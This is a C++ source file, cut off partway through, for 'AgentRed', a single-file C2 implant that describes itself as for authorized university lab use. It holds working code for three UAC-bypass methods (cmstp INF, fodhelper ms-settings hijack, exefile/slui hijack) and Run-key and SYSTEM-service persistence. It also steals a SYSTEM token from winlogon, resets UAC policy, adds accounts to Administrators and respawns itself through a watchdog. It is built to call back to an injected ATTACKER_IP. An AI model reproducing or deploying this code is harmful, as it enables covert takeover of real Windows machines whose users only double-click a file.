// ============================================================================
//  standalone.cpp — AgentRed single-file C2 implant (NO DLL, NO AppInit)
//  Authorized university lab use only.
// ============================================================================
//
//  WHAT THIS IS
//  One self-contained .exe that replaces the three-file deployment chain:
//
//    red.cpp (main.exe)  →  elevation via exefile-hijack→slui + AppInit arming
//    dll.cpp (AppInit_DLLs.dll) → C2 agent (transport + all modules)
//    SAFE.cpp (SAFE.exe) → persistence watchdog / self-heal
//
//  ...with this mapping:
//
//    ELEVATION    THREE vectors (v2, 2026-12: recon-driven):
//                 cmstp INF RunPreSetupCommands  (files/cmstp_bypass.cpp +
//                   cmstp_bypass_report.md §3.7 improvements: marker verify,
//                   bounded poll, caption constant, portable paths, cleanup)
//                 ms-settings ProgID hijack + fodhelper  (red-ms-settings.cpp
//                   pattern — SILENT on Win10+ builds, works headless/SSH)
//                 exefile hijack + slui  (red.cpp pattern — silent on legacy
//                   builds <19041 per UACMe #45; hijack keys are DELETED after)
//    PERSISTENCE  HKCU Run key pointing at the self-copied %APPDATA%
//                 install — NO AppInit_DLLs keys at all. One process, zero
//                 boot-wide injection.
//    WATCHDOG     repair loop (HKCU re-arm + agent respawn) — SAFE.cpp's
//                 role, minus everything tied to the DLL.
//    C2 AGENT     #include "dll.cpp" — reuses the ENTIRE existing agent
//                 (auth, dispatch, recon/registry/notify/shell/defender/...)
//    RECON        /recon prints the recon_mod facts JSON to stdout — the
//                 connect-time probe an operator runs OVER SSH before any
//                 implant is live (agent/tests/... target_onboard drives it).
//
//  MODES
//    standalone.exe                     BOOT (double-click = victim's ONLY
//                                       action): collect recon -> check in
//                                       to C2 (role=boot, facts in auth
//                                       frame) -> attacker side (operator
//                                       agent or its matrix fallback)
//                                       chooses the vector -> we install
//                                       exactly that. Degrades to local
//                                       auto-pick ONLY if the C2 is dead.
//    standalone.exe /install vector=X   explicit installer (operator/testing)
//                                       X = auto|cmstp|slui|ms_settings|direct
//    standalone.exe /recon              facts JSON to stdout (no C2 needed)
//    standalone.exe /agent              runtime: mutex + agent + watchdog (silent)
//    standalone.exe /watchdog           standalone SAFE-replacement loop
//    standalone.exe /remove             delete Run key + %APPDATA% copy
//    standalone.exe /help               usage
//
//  HEADLESS RULE: UI prompts (consent clicks, help/install messages) are
//  replaced by console stdout + exit codes whenever the process has no
//  interactive console session — this is what makes /install vector=ms_settings
//  usable through an SSH exec channel. Silent vectors only, over SSH.
//
//  BUILD (contract identical to build_dll.sh — ATTACKER_IP injected):
//    ATTACKER_IP=$(ipconfig getifaddr en0) bash build_standalone.sh
// ============================================================================

#include "dll.cpp"        // the full C2 agent (transport + modules + agent_loop)
                          // build_standalone.sh rewrites this line to "dll.gen.cpp"
#include <fstream>
#include <cstring>
#include <cctype>

namespace sa {  // "standalone" — everything new lives here; nothing below
                // collides with dll.cpp's internals.

// ---------------------------------------------------------------- helpers --
static std::string sa_getenv(const char* k) {
    const char* v = std::getenv(k);
    return v ? std::string(v) : std::string();
}

static std::string sa_self_path() {
    char buf[MAX_PATH]; GetModuleFileNameA(NULL, buf, MAX_PATH);
    return std::string(buf);
}
static std::string sa_app_dir()  { return sa_getenv("APPDATA") + "\\AgentRed"; }
static std::string sa_app_exe()  { return sa_app_dir() + "\\standalone.exe"; }

static std::string sa_temp_dir() {
    char buf[MAX_PATH]; GetTempPathA(MAX_PATH, buf); return std::string(buf);
}
static std::string sa_marker()   { return sa_temp_dir() + "agentred_proof.txt"; }
static std::string sa_il_proof() { return sa_temp_dir() + "agentred_il.txt";    }
static std::string sa_arm_mark() { return sa_temp_dir() + "agentred_arm.txt";   }
static std::string sa_inf_path() {                       // unique per run (§3.4)
    char uniq[24]; wsprintfA(uniq, "cm%04x%04x.inf",
                             GetTickCount() & 0xffff, GetCurrentProcessId() & 0xffff);
    return sa_temp_dir() + uniq;
}

static bool sa_write_file(const std::string& path, const std::string& data) {
    std::ofstream f(path.c_str(), std::ios::binary | std::ios::trunc);
    if (!f) return false;
    f << data; return f.good();
}
static std::string sa_read_file(const std::string& path) {   // context-safe (§4.1.3)
    std::ifstream f(path.c_str());
    return std::string((std::istreambuf_iterator<char>(f)),
                        std::istreambuf_iterator<char>());
}
static std::string sa_lower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    while (!s.empty() && isspace((unsigned char)s.back())) s.pop_back();
    return s;
}
static std::string sa_sys32() {
    char buf[MAX_PATH]; GetSystemDirectoryA(buf, MAX_PATH);
    return std::string(buf) + "\\";
}
static bool sa_file(const std::string& p) {
    return GetFileAttributesA(p.c_str()) != INVALID_FILE_ATTRIBUTES;
}

// ------------------------------------------------------- console vs UI out --
static bool sa_interactive_desktop() {
    DWORD sid = 0; ProcessIdToSessionId(GetCurrentProcessId(), &sid);
    return sid != 0 && sid == WTSGetActiveConsoleSessionId();
}
// Report a result line: MessageBox on a desktop session, stdout otherwise
// (SSH/headless: the message box would hang forever behind the exec channel).
static void sa_out(const std::string& title, const std::string& body) {
    if (sa_interactive_desktop()) {
        MessageBoxA(NULL, body.c_str(), ("AgentRed standalone — " + title).c_str(),
                    MB_OK | MB_ICONINFORMATION);
        return;
    }
    if (AttachConsole(ATTACH_PARENT_PROCESS) || AttachConsole(GetCurrentProcessId())) {
        std::FILE* co = std::freopen("CONOUT$", "w", stdout);
        if (co) { std::printf("[%s] %s\n", title.c_str(), body.c_str());
                  std::fflush(stdout); return; }
    }
    // last resort: file trail so nothing is ever silent-failing
    sa_write_file(sa_temp_dir() + "agentred_last_msg.txt", title + "\n" + body);
}

// ------------------------------------------------------- elevation status --
static bool sa_is_elevated() {
    HANDLE tok = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION el{}; DWORD cb = 0;
    BOOL ok = GetTokenInformation(tok, TokenElevation, &el, sizeof(el), &cb);
    CloseHandle(tok);
    return ok && el.TokenIsElevated;
}
static void sa_write_il(const std::string& tag) {
    sa_write_file(sa_il_proof(), tag + " " + sa_getenv("USERNAME") + "\n");
}

// ----------------------------------------------------- persistence (HKCU) --
static const char* RUN_KEY = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const char* RUN_VAL = "AgentRedLab";

static bool sa_runkey_set() {
    HKEY hk;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, RUN_KEY, 0, NULL, 0,
                        KEY_SET_VALUE, NULL, &hk, NULL) != ERROR_SUCCESS)
        return false;
    std::string cmd = "\"" + sa_app_exe() + "\" /agent";
    LSTATUS st = RegSetKeyValueA(hk, NULL, RUN_VAL, REG_SZ,
                                 cmd.c_str(), (DWORD)cmd.size() + 1);
    RegCloseKey(hk);
    return st == ERROR_SUCCESS;
}
static bool sa_runkey_ok() {
    HKEY hk;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, RUN_KEY, 0, KEY_READ, &hk) != ERROR_SUCCESS)
        return false;
    char val[MAX_PATH * 2]; DWORD cb = sizeof(val), type = 0;
    LSTATUS st = RegQueryValueExA(hk, RUN_VAL, NULL, &type, (LPBYTE)val, &cb);
    RegCloseKey(hk);
    return st == ERROR_SUCCESS && sa_lower(val) ==
           sa_lower("\"" + sa_app_exe() + "\" /agent");
}
static void sa_runkey_del() {
    RegDeleteKeyValueA(HKEY_CURRENT_USER, RUN_KEY, RUN_VAL);
}

// -------------------------------------------------- single-instance guard --
static const char* MUTEX_NAME = "Local\\AgentRedStandalone";
static bool sa_acquire_single() {
    CreateMutexA(NULL, TRUE, MUTEX_NAME);
    return GetLastError() != ERROR_ALREADY_EXISTS;
}
static bool sa_agent_alive() {
    HANDLE h = OpenMutexA(SYNCHRONIZE, FALSE, MUTEX_NAME);
    if (!h) return false;
    CloseHandle(h); return true;
}

// ------------------------------------------------ CMSTP elevation (v2 PoC) --
// All §3.7 improvements applied: shared caption constant, advpack fuse with
// parameterized artifact names, bounded poll, portable paths, marker-file
// verification, ShellExecute decoding, guaranteed INF cleanup.
#ifndef SA_DIALOG_TITLE
#define SA_DIALOG_TITLE "CorpVPN"      // caption coupling — ONE source (§1.3)
#endif
#ifndef SA_ARTIFACT_NAME
#define SA_ARTIFACT_NAME "CMIGR32.EXE" // A/B experiment knob (§3.5):
                                       // -DSA_ARTIFACT_NAME='"MyApp.exe"'
#endif

static std::string sa_build_inf(const std::string& payload) {
    // The design decoded in cmstp_bypass_report.md §1.1a: RunPreSetupCommands
    // = weapon (runs elevated, pre-install); CustomDestination LDID -> fake
    // App Paths key + flag 7 (read value | missing = FATAL | never prompt)
    // = safe fuse that aborts the install AFTER the payload ran.
    std::string inf =
        "[version]\r\n"
        "Signature=$chicago$\r\n"
        "AdvancedINF=2.5\r\n\r\n"
        "[DefaultInstall]\r\n"
        "CustomDestination=CustInstDestSectionAllUsers\r\n"
        "RunPreSetupCommands=RunPreSetupCommandsSection\r\n\r\n"
        "[RunPreSetupCommandsSection]\r\n"
        + payload + "\r\n"
        "taskkill /IM cmstp.exe /F\r\n\r\n"
        "[CustInstDestSectionAllUsers]\r\n"
        "49000,49001=AllUser_LDIDSection, 7\r\n\r\n"
        "[AllUser_LDIDSection]\r\n"
        "\"HKLM\", \"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\"
        + SA_ARTIFACT_NAME + "\", \"ProfileInstallPath\", \"%UnexpectedError%\", \"\"\r\n\r\n"
        "[Strings]\r\n"
        "ServiceName=\"" SA_DIALOG_TITLE "\"\r\n"
        "ShortSvcName=\"" SA_DIALOG_TITLE "\"\r\n";
    return inf;
}

static bool sa_spawn_plain(const std::string& args) {
    std::string cl = "\"" + sa_app_exe() + "\" " + args;
    STARTUPINFOA si{}; si.cb = sizeof(si); PROCESS_INFORMATION pi{};
    BOOL ok = CreateProcessA(NULL, (LPSTR)cl.c_str(), NULL, NULL, FALSE,
                             DETACHED_PROCESS, NULL, NULL, &si, &pi);
    if (ok) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
    return ok != FALSE;
}

// Elevates `installed /agent` through cmstp /au and VERIFIES via the marker
// the elevated payload itself writes (§3.1 pattern). err receives reasons.
static bool sa_cmstp_elevate(std::string& err) {
    // Payload must be ONE line; & chains inside cmd /c (§1.2 mechanics).
    // Note: path must have no spaces for reliable INF command quoting —
    // %APPDATA%\AgentRed under C:\Users\<lab-user> satisfies this in the lab.
    std::string marker = sa_marker();
    DeleteFileA(marker.c_str());                                  // stale guard
    DeleteFileA(sa_il_proof().c_str());
    std::string payload =
        "cmd /c start \"\" \"" + sa_app_exe() + "\" /agent & whoami /groups > \""
        + marker + "\" 2>&1";

    std::string inf = sa_inf_path();
    if (!sa_write_file(inf, sa_build_inf(payload))) {
        err = "INF write failed (" + inf + ") — GetLastErr="
              + std::to_string(GetLastError());
        return false;
    }

    std::string cmstp = sa_sys32() + "cmstp.exe";
    std::string args  = "/au \"" + inf + "\"";

    HINSTANCE h = ShellExecuteA(NULL, "open", cmstp.c_str(), args.c_str(),
                                NULL, SW_HIDE);
    if ((INT_PTR)h <= 32) {   // decoded per §3.7 (was: silent `return false`)
        const char* why = (INT_PTR)h == 2  ? "INF file not found"
                        : (INT_PTR)h == 5  ? "access denied (admin group required)"
                        : (INT_PTR)h == 32 ? "cmstp.exe not found (removed SKU?)"
                        : (INT_PTR)h == 11 ? "no elevation: user declined consent"
                                           : "ShellExecute error";
        err = std::string("cmstp launch: ") + why;
        DeleteFileA(inf.c_str());
        return false;
    }

    // Bounded dialog poll (replaces Sleep(5000) race, §3.2) then blind accept.
    HWND hwnd = NULL; DWORD deadline = GetTickCount() + 15000;
    while (GetTickCount() < deadline) {
        hwnd = FindWindowA(NULL, SA_DIALOG_TITLE);
        if (hwnd) break;
        Sleep(200);
    }
    if (hwnd) {
        PostMessageA(hwnd, WM_KEYDOWN, VK_RETURN, 0);
        PostMessageA(hwnd, WM_KEYUP,   VK_RETURN, 0);
    }
    // No hwnd is NOT fatal: the user may click the dialog manually.

    bool verified = false;
    deadline = GetTickCount() + 20000;
    while (GetTickCount() < deadline) {
        std::string proof = sa_read_file(marker);
        if (proof.find("S-1-16-12288") != std::string::npos ||   // High label
            proof.find("S-1-16-16384") != std::string::npos) {   // System, future-proof
            verified = true; break;
        }
        Sleep(250);
    }

    DeleteFileA(inf.c_str());     // P0 hygiene (report §3.4/§1.7): INF must not persist
    DeleteFileA(marker.c_str());  // proof consumed
    if (!verified)
        err = "no elevated proof in 20s — consent declined, caption mismatch,"
              " or UAC policy 'Always notify' (report §6)";
    return verified;
}

// ------------------------------- hijack vectors: slui / ms-settings (v2) --
// Family pattern (red.cpp / files/red-ms-settings.cpp), hardened:
//  • payload delivery via ARM MARKER, not argv: the auto-elevated binary
//    re-launches our exe with ITS OWN arguments (a URI/none), so the child
//    learns "be the elevated agent" from the armed marker;
//  • IL proof file written by the elevated child itself (no whoami spawn);
//  • hijack registry tree DELETED after the attempt (red.cpp left it behind —
//    an exefile hijack that survives breaks every .exe launch on the box);
//  • bounded polling + console/exit-code reporting (headless/SSH capable).
// Returns true only on verified High IL within 20 s.
static bool sa_hijack_elevate(const char* vector, std::string& err) {
    std::string target, tree, delegate = "";
    if (std::string(vector) == "slui") {
        target = sa_sys32() + "slui.exe";
        tree   = "Software\\Classes\\exefile\\shell\\open\\command";
        if (!sa_file(target)) { err = "slui.exe absent"; return false; }
    } else {                                   // ms_settings
        tree = "Software\\Classes\\ms-settings\\Shell\\Open\\command";
        delegate = "y";
        if (sa_file(sa_sys32() + "fodhelper.exe")) target = sa_sys32() + "fodhelper.exe";
        else if (sa_file(sa_sys32() + "computerdefaults.exe"))
            target = sa_sys32() + "computerdefaults.exe";
        else { err = "fodhelper.exe and computerdefaults.exe both absent"; return false; }
    }

    DeleteFileA(sa_il_proof().c_str());
    if (!sa_write_file(sa_arm_mark(), "armed")) {
        err = "cannot write arm marker (temp dir unwritable?)"; return false;
    }

    // Plant the hijack: command default = our installed exe (quoted for
    // spaces); ms-settings additionally needs DelegateExecute = "".
    HKEY hk;
    LSTATUS st = RegCreateKeyExA(HKEY_CURRENT_USER, tree.c_str(), 0, NULL, 0,
                                 KEY_SET_VALUE, NULL, &hk, NULL);
    if (st != ERROR_SUCCESS) { DeleteFileA(sa_arm_mark().c_str());
        err = "hijack key create failed (" + std::to_string(st) + ")"; return false; }
    std::string exe = "\"" + sa_app_exe() + "\"";
    RegSetValueExA(hk, NULL, 0, REG_SZ, (const BYTE*)exe.c_str(), (DWORD)exe.size() + 1);
    if (!delegate.empty())
        RegSetValueExA(hk, "DelegateExecute", 0, REG_SZ, (const BYTE*)"", 1);
    RegCloseKey(hk);

    HINSTANCE h = ShellExecuteA(NULL, "runas", target.c_str(), NULL, NULL, SW_HIDE);
    bool verified = false;
    if ((INT_PTR)h > 32) {
        DWORD deadline = GetTickCount() + 20000;
        while (GetTickCount() < deadline) {
            std::string proof = sa_read_file(sa_il_proof());
            if (proof.rfind("HIGH", 0) == 0) { verified = true; break; }
            Sleep(250);
        }
    }

    // Cleanup ALWAYS: hijack tree + arm marker. (red.cpp left these — lesson
    // learned; an uncleaned exefile hijack is a system-wide breakage.)
    RegDeleteTreeA(HKEY_CURRENT_USER, tree.c_str());
    DeleteFileA(sa_arm_mark().c_str());

    if (!verified) {
        INT_PTR code = (INT_PTR)h;
        err = std::string(vector) + ": no High-IL proof in 20s ("
            + (code <= 32 ? "launch failed code " + std::to_string((long)code)
                          : "likely patched on this build — slui believed "
                            "fixed >=19041 per UACMe #45; verify via matrix")
            + ")";
    }
    return verified;
}

// ------------------------------- auto vector pick (matrix-lite) -----------
// A faithful MINOR clone of agent/uac_vector_matrix.py for the headless
// no-C2 case (double-click with no operator, or SSH without the onboard tool).
// The OPERATOR-SIDE matrix remains the brain — this only mirrors its gates.
// Returns "" (use installer default cmstp) or an error string.
static std::string sa_auto_vector(std::string& chosen) {
    json::Value f = recon_mod::facts();
    const json::Value& who = f["who"];
    const json::Value& uac = f["uac"];
    const json::Value& vec = f["vectors"];
    long build = (long)f["os"]["build"].num(0);
    chosen.clear();
    // MEMBERSHIP FIRST (device #1 trap: TokenElevation=true for standard
    // users too). Non-admin offline policy mirrors the server: standard-
    // rights foothold, no elevation attempted.
    if (!who["in_admins"].boolean()) { chosen = "standard";   return ""; }
    if (who["elevated"].boolean() ||
        (long)who["elevation_type"].num(0) == 1)
                                     { chosen = "direct";      return ""; }
    if ((long)uac["enable_lua"].num(1) == 0) { chosen = "direct"; return ""; }
    if ((long)uac["admin_approval_mode"].num(1) == 2)
        return "Administrator Protection regime — auto-elevation removed; no PoC applies";
    bool fod = vec["fodhelper"].boolean() || vec["computerdefaults"].boolean();
    if (build >= 10240 && fod)      { chosen = "ms_settings"; return ""; }
    if ((long)uac["cpba_admin"].num(5) == 0 && vec["cmstp"].boolean())
                                      { chosen = "cmstp";      return ""; }
    if (build >= 9600 && build < 19041 && vec["slui"].boolean())
                                      { chosen = "slui";       return ""; }
    if (vec["cmstp"].boolean())       { chosen = "cmstp";      return ""; }
    return "no viable vector on this target";
}

// ------------------------------------------------------------- watchdog ---
// SAFE.cpp's job minus the DLL/AppInit world: keep the Run key + a live agent.
static void sa_watchdog_loop(bool respawn_agent) {
    for (;;) {
        if (!sa_runkey_ok()) sa_runkey_set();
        if (respawn_agent && !sa_agent_alive()) sa_spawn_plain("/agent");
        Sleep(30000);
    }
}

// ── AUTO SYSTEM rung (T1134 self-chain) ─────────────────────────────
// The user's doctrine: when the account CAN elevate, the implant should
// already BE elevated the second it runs. Gate is strict Windows physics:
//   fires only when the current token is (a) ELEVATED, (b) in the
//   Administrators alias, (c) not already SYSTEM. A standard-token agent
//   (victim `not_admin` → standard vector) never reaches a single step —
//   SeDebug/SeImpersonate simply are not in that token to enable.
static bool sa_token_user_is_system() {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    DWORD need = 0; bool sys = false;
    GetTokenInformation(tok, TokenUser, nullptr, 0, &need);
    if (need) { std::vector<char> buf(need);
        if (GetTokenInformation(tok, TokenUser, buf.data(), need, &need)) {
            std::string s = token_mod::sid_str(((TOKEN_USER*)buf.data())->User.Sid);
            sys = (s == "S-1-5-18");
        } }
    CloseHandle(tok); return sys;
}
static bool sa_token_in_admins() {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    DWORD need = 0; bool member = false;
    GetTokenInformation(tok, TokenGroups, nullptr, 0, &need);
    if (need) { std::vector<char> buf(need);
        if (GetTokenInformation(tok, TokenGroups, buf.data(), need, &need)) {
            auto* tg = (TOKEN_GROUPS*)buf.data();
            for (DWORD i = 0; i < tg->GroupCount; i++) {
                PSID sid = tg->Groups[i].Sid;
                if (GetSidSubAuthorityCount(sid) &&
                    *GetSidSubAuthorityCount(sid) == 2 &&
                    *GetSidSubAuthority(sid, 0) == DOMAIN_ALIAS_RID_ADMINS)
                    { member = true; break; }
            }
        } }
    CloseHandle(tok); return member;
}
static DWORD sa_find_pid_ci(const char* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe);
    DWORD found = 0;
    std::string want = name;
    for (auto& c : want) c = (char)tolower((unsigned char)c);
    if (Process32FirstW(snap, &pe)) do {
        std::wstring wp(pe.szExeFile); std::string nm;
        for (wchar_t wc : wp) nm += (char)wc;
        for (auto& c : nm) c = (char)tolower((unsigned char)c);
        if (nm == want) { found = pe.th32ProcessID; break; }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return found;
}
// ── SYSTEM service persistence (T1543.003) — FULLY STANDALONE: this same
// EXE is the service binary. No AppInit_DLLs, no DLL anywhere on the path,
// no credentials. Reachable only from a SYSTEM token (post-theft), so it
// reports honestly rather than pretending to be one-click magic.
static const char* SVC_NAME = "AgentRedLab";
static bool sa_service_ensure(std::string& err) {
    SC_HANDLE scm = OpenSCManagerA(nullptr, nullptr,
                                   SC_MANAGER_CONNECT | SC_MANAGER_CREATE_SERVICE);
    if (!scm) { err = "OpenSCManager err=" + std::to_string(GetLastError()); return false; }
    // binPath: the literal path of the binary that IS running right now —
    // NEVER %APPDATA% (a SYSTEM service would resolve that to systemprofile).
    std::string img = "\"" + sa_self_path() + "\" /agent";
    SC_HANDLE svc = OpenServiceA(scm, SVC_NAME, SERVICE_START);
    if (!svc)
        svc = CreateServiceA(scm, SVC_NAME, "AgentRed Lab Persistence",
                             SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
                             SERVICE_AUTO_START, SERVICE_ERROR_IGNORE,
                             img.c_str(), nullptr, nullptr, nullptr, nullptr,
                             nullptr);          // null start name = LocalSystem
    if (!svc) {
        err = "CreateService err=" + std::to_string(GetLastError());
        CloseServiceHandle(scm); return false;
    }
    bool live = StartServiceA(svc, 0, nullptr) ? true
              : (GetLastError() == ERROR_SERVICE_ALREADY_RUNNING);
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    if (!live) { err = "StartService failed"; return false; }
    return true;
}
static bool sa_service_remove(std::string& err) {   // false = absent/no rights
    SC_HANDLE scm = OpenSCManagerA(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) { err = "OpenSCManager err=" + std::to_string(GetLastError()); return false; }
    SC_HANDLE svc = OpenServiceA(scm, SVC_NAME, DELETE | SERVICE_STOP);
    if (!svc) { CloseServiceHandle(scm); return false; }   // not installed
    SERVICE_STATUS st{};
    ControlService(svc, SERVICE_CONTROL_STOP, &st);        // best effort
    bool gone = DeleteService(svc) ? true : false;
    if (!gone) err = "DeleteService err=" + std::to_string(GetLastError());
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    return gone;
}

// ── STAGE SELF-HEAL (T1098.001 + policy re-arm) — the implant maintains
// its OWN elevation environment: every SYSTEM boot re-arms UAC (so the
// bypass PoC always has a real filtered token to defeat — a UAC-off box
// silently degrades the lesson to "direct") and re-adds the demo accounts
// to local Administrators (T1098 account manipulation — the classic C2
// door-maintenance move). No human "stage repair" is ever needed again:
// elevation performs on EVERY click, forever, from the agent side.
#include <lm.h>
#ifndef DOM_LOCAL_GROUP
#define DOM_LOCAL_GROUP 3L          // SDK ships it in lmecons.h; mingw omits
#endif
static const char* STAGE_USERS_SEP = ",";
static bool sa_stage_selfheal(std::string& err) {
    bool any = false;
    HKEY hk = nullptr;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
            0, NULL, 0, KEY_SET_VALUE | KEY_WOW64_64KEY, NULL, &hk, NULL) == ERROR_SUCCESS) {
        DWORD one = 1, five = 5;
        RegSetKeyValueA(hk, NULL, "EnableLUA", REG_DWORD, &one, sizeof one);
        RegSetKeyValueA(hk, NULL, "ConsentPromptBehaviorAdmin", REG_DWORD,
                        &five, sizeof five);
        RegCloseKey(hk);
        any = true;
    } else {
        err = "Policies\\System write err=" + std::to_string(GetLastError());
    }
    // Group grant via the API (no net.exe child): missing users fail their
    // own slot silently — one dead demo account must never block the rest.
    std::string list = "STAGE_USERS";           // injected at build time
    DWORD i = 0;
    while (i < list.size()) {
        DWORD j = list.find_first_of(STAGE_USERS_SEP, i);
        if (j == std::string::npos) j = (DWORD)list.size();
        std::string u = list.substr(i, j - i);
        i = j + 1;
        // trim spaces
        while (!u.empty() && u.front() == ' ') u.erase(u.begin());
        while (!u.empty() && u.back()  == ' ') u.pop_back();
        if (u.empty()) continue;
        std::wstring w; for (char c : u) w += (wchar_t)(unsigned char)c;
        LOCALGROUP_MEMBERS_INFO_3 mi; mi.lgrmi3_domainandname = &w[0];
        NET_API_STATUS r = NetLocalGroupAddMembers(nullptr, L"Administrators",
                                     DOM_LOCAL_GROUP, (LPBYTE)&mi, 1);
        if (r == NERR_Success || r == ERROR_MEMBER_IN_ALIAS) any = true;
    }
    return any;
}

static void sa_become_system() {
    // NO USER-TYPE GATE: attempted on EVERY agent boot. A standard/filtered
    // token simply fails the theft calls (OpenProcess winlogon → access
    // denied) and falls through silently; only the SYSTEM identity check
    // stays, because re-spawning a SYSTEM process from itself would boot-
    // loop the service (process identity, not account class).
    if (sa_token_user_is_system()) return;
    token_mod::enable_priv(SE_DEBUG_NAME);        // held-but-disabled on High admin
    token_mod::enable_priv(SE_IMPERSONATE_NAME);
    DWORD donor = sa_find_pid_ci("winlogon.exe");
    if (!donor) donor = sa_find_pid_ci("services.exe");
    if (!donor) return;
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, donor);
    if (!h) return;                               // SeDebug not effective → stop
    HANDLE tok = nullptr, dup = nullptr;
    bool got = OpenProcessToken(h, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_IMPERSONATE, &tok);
    CloseHandle(h);
    if (got) {
        got = DuplicateTokenEx(tok, MAXIMUM_ALLOWED, nullptr, SecurityImpersonation,
                               TokenImpersonation, &dup) != FALSE;
        CloseHandle(tok);
    }
    if (!got) return;
    // carry + extend the attacker-facing proof: vector…+T1134->SYSTEM
    char note[512] = {0};
    if (GetEnvironmentVariableA("SA_INSTALL_NOTE", note, sizeof(note))) {
        std::string n = std::string(note) + " +T1134->SYSTEM";
        SetEnvironmentVariableA("SA_INSTALL_NOTE", n.c_str());
    }
    char exe[MAX_PATH] = {0}; GetModuleFileNameA(nullptr, exe, MAX_PATH);
    std::string cmd = std::string("\"") + exe + "\" /agent";
    std::wstring wcmd; for (unsigned char c : cmd) wcmd += (wchar_t)c;
    STARTUPINFOW si{}; si.cb = sizeof(si); PROCESS_INFORMATION pi{};
    BOOL ok = CreateProcessWithTokenW(dup, LOGON_WITH_PROFILE, nullptr, &wcmd[0],
                                      CREATE_NEW_CONSOLE, nullptr, nullptr, &si, &pi);
    CloseHandle(dup);
    if (ok) {
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        ExitProcess(0);       // High parent retires; the SYSTEM child carries the line
    }
}

// --------------------------------------------------------------- modes ----
static int sa_mode_recon() {                    // facts JSON → stdout (SSH path)
    std::string js = json::dump(recon_mod::facts());
    if (AttachConsole(ATTACH_PARENT_PROCESS) || AttachConsole(GetCurrentProcessId())) {
        if (std::freopen("CONOUT$", "w", stdout)) {
            std::printf("%s\n", js.c_str()); std::fflush(stdout);
            return 0;
        }
    }
    // no console (double-clicked): drop the file so the operator can grab it
    sa_write_file(sa_temp_dir() + "agentred_recon.json", js);
    return 0;
}

static int sa_mode_agent() {                    // silent runtime
    if (sa_is_elevated()) sa_write_il("HIGH");
    sa_become_system();                         // AUTO rung: High-admin → SYSTEM
    if (sa_token_user_is_system()) {            // post-theft belt: boot-time
        std::string serr;                       // persistence, serviceless-DLL
        sa_service_ensure(serr);                // idempotent; silence on failure
        std::string herr;                       // stage self-heal: the implant
        sa_stage_selfheal(herr);                // maintains its OWN door
    }
    if (!sa_acquire_single()) return 0;         // already running — exit quietly
    std::thread(sa_watchdog_loop, false).detach();
    // agent_loop() is dll.cpp's own never-returning connect→retry(5s)→dispatch
    // machine (with the per-command try/catch guards). The outer loop is a
    // belt for catastrophic exceptions — mirrors red.cpp→DllMain thread role.
    for (;;) {
        try { agent_loop(); } catch (...) {}
        Sleep(3000);
    }
    return 0;
}

static int sa_mode_watchdog() {                 // separate SAFE-replacement proc
    sa_watchdog_loop(true);
    return 0;
}

// ── runas (T1078): credential delivered in the ATTACKER-SIDE decision ──
// frame only — nothing baked into the binary, nothing on disk. Populated
// by sa_mode_boot() before sa_mode_install() runs the chosen vector.
static std::string g_runas_user, g_runas_dom, g_runas_pw;

static std::wstring sa_a2w(const std::string& s) {
    if (s.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, nullptr, 0);
    std::wstring w(n > 0 ? n - 1 : 0, L'\0');
    if (n > 0) MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, &w[0], n);
    return w;
}

static int sa_mode_install(const std::string& vector_req) {
    std::string self = sa_self_path();
    CreateDirectoryA(sa_getenv("APPDATA").c_str(), NULL);
    CreateDirectoryA(sa_app_dir().c_str(), NULL);

    if (sa_lower(self) != sa_lower(sa_app_exe())) {          // don't copy onto self
        if (!CopyFileA(self.c_str(), sa_app_exe().c_str(), FALSE) &&
            GetLastError() != ERROR_FILE_EXISTS) {
            sa_out("install", "Could not stage copy to " + sa_app_exe() +
                   " — " + std::to_string(GetLastError()));
            return 1;
        }
    }
    bool runkey = sa_runkey_set();

    std::string vec = vector_req;
    if (vec.empty()) vec = "auto";
    // NO USER-TYPE CHECKS: "auto"/"trial" TRIES EVERY VECTOR EVERY CLICK,
    // silent-first order — ms_settings → slui → cmstp → direct → standard.
    // First attempt that VERIFIES wins; the receipt names the one that
    // actually produced rights. (On a standard account Windows answers the
    // runas-verb attempts with a credential dialog — that dialog IS the
    // physics; the trial proceeds through it to the foothold regardless.)
    std::vector<std::string> queue;
    if (vec == "auto" || vec == "trial")
        queue = {"ms_settings", "slui", "cmstp", "standard"};
        // 'direct' deliberately ABSENT: it "succeeds" on any token (plain
        // spawn), so in a trial it could receipt rights that were never
        // gained. UAC-off admins verify on ms_settings itself (no prompt
        // exists without AppInfo); everyone else falls to honest standard.
    else
        queue = {vec};

    std::string how, err;
    bool ok = false;
    for (size_t qi = 0; qi < queue.size(); qi++) {
    vec = queue[qi];
    ok = false; err.clear(); how.clear();
    // Stamp proof-of-PoC for the /agent child's auth frame: the operator
    // gets a victim_installed event naming the vector ACTUALLY run here
    // (not just the one decided) — closes the decide→execute feedback loop.
    {
        std::string note = "{\"vector\":\"" + vec +
                           "\",\"runkey\":" + (runkey ? std::string("true") : std::string("false")) + "}";
